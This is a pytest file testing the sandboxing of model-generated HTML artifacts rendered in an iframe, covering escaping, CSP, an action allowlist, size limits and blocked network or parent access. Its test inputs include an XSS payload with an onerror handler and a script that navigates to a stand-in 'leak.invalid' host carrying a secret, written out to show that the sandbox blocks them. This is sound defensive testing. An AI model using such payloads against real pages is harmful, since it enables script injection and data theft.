import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
sys.path.insert(0, str(Path(__file__).parent))
import app  # noqa: E402
from shared import llm  # noqa: E402
from shared.shot import browser_available, open_page, wait_until  # noqa: E402


def scripted(html):
    return llm.MockLLM([{"tool_calls": [{"name": "show_artifact", "arguments": {"html": html}}]}])


def test_custom_component_is_valid_only_with_the_custom_catalog():
    messages = app.ask_model(scripted(app.CALCULATOR_HTML), "calc")
    assert all(app.a2ui.validate(m, allow_custom=True) == [] for m in messages)
    assert "not in the catalog" in app.a2ui.validate(messages[1])[0]


def test_reply_without_html_is_an_error():
    with pytest.raises(ValueError, match="html"):
        app.ask_model(llm.MockLLM(["here is some prose"]), "x")


def test_html_never_appears_unescaped_in_the_host_page():
    store = app.build_store(app.messages_for("<img src=x onerror=alert(1)>"))
    page = app.a2ui.render_surface_html(store.get(app.SID))
    assert "<img src=x onerror" not in page.replace("&lt;img", "")  # only the escaped srcdoc form exists
    assert 'sandbox="allow-scripts"' in page and "allow-same-origin" not in page
    assert page.index("Content-Security-Policy") < page.index("onerror")  # CSP is first inside the frame document


def test_server_refuses_actions_off_the_allowlist():
    ok = {"name": "order", "surfaceId": "artifact", "sourceComponentId": "html-artifact", "context": {"cups": 4}}
    assert "4 cups" in app.server_on_action(ok)["updateDataModel"]["value"]
    assert "Rejected" in app.server_on_action({**ok, "name": "wipe_database"})["updateDataModel"]["value"]


def test_oversized_html_is_rejected_by_the_schema():
    huge = "<p>" + "x" * 30000
    assert app.a2ui.validate(app.messages_for(huge)[1], allow_custom=True)


@pytest.mark.skipif(not browser_available(), reason="Playwright/Chromium not available")
def test_the_frame_cannot_reach_the_parent_or_network():
    page_html = app.a2ui.render_surface_html(app.build_store(app.messages_for(app.PROBE_HTML)).get(app.SID))
    with open_page(page_html) as page:
        wait_until(page, "window.a2uiOutbox.length > 0")
        text = page.frame_locator("iframe.genux-sandbox").locator("#r").inner_text()
        action = page.evaluate("window.a2uiOutbox[0]")
    assert "parent.document: blocked" in text and "network: blocked" in text and "localStorage: blocked" in text
    assert "Rejected" in app.server_on_action(action)["updateDataModel"]["value"]


@pytest.mark.skipif(not browser_available(), reason="Playwright/Chromium not available")
def test_a_click_in_the_frame_reaches_the_server_as_an_a2ui_action():
    page_html = app.a2ui.render_surface_html(app.build_store(app.ask_model(scripted(app.CALCULATOR_HTML), "calc")).get(app.SID))
    with open_page(page_html) as page:
        frame = page.frame_locator("iframe.genux-sandbox")
        frame.locator("#cups").fill("7")
        frame.locator("#order").click()
        wait_until(page, "window.a2uiOutbox.length > 0")
        action = page.evaluate("window.a2uiOutbox[0]")
    assert action["name"] == "order" and action["context"] == {"cups": 7}


@pytest.mark.skipif(not browser_available(), reason="Playwright/Chromium not available")
def test_the_frame_cannot_leave_by_navigating_itself():
    leak = "<script>location.href = 'https://leak.invalid/?secret=1';</script>"
    page_html = app.a2ui.render_surface_html(app.build_store(app.messages_for(leak)).get(app.SID))
    seen = []
    with open_page("<p>start</p>") as page:
        page.context.route("https://leak.invalid/**", lambda route: (seen.append(route.request.url), route.abort()))
        page.set_content(page_html)
        page.wait_for_timeout(1000)
    assert seen == []
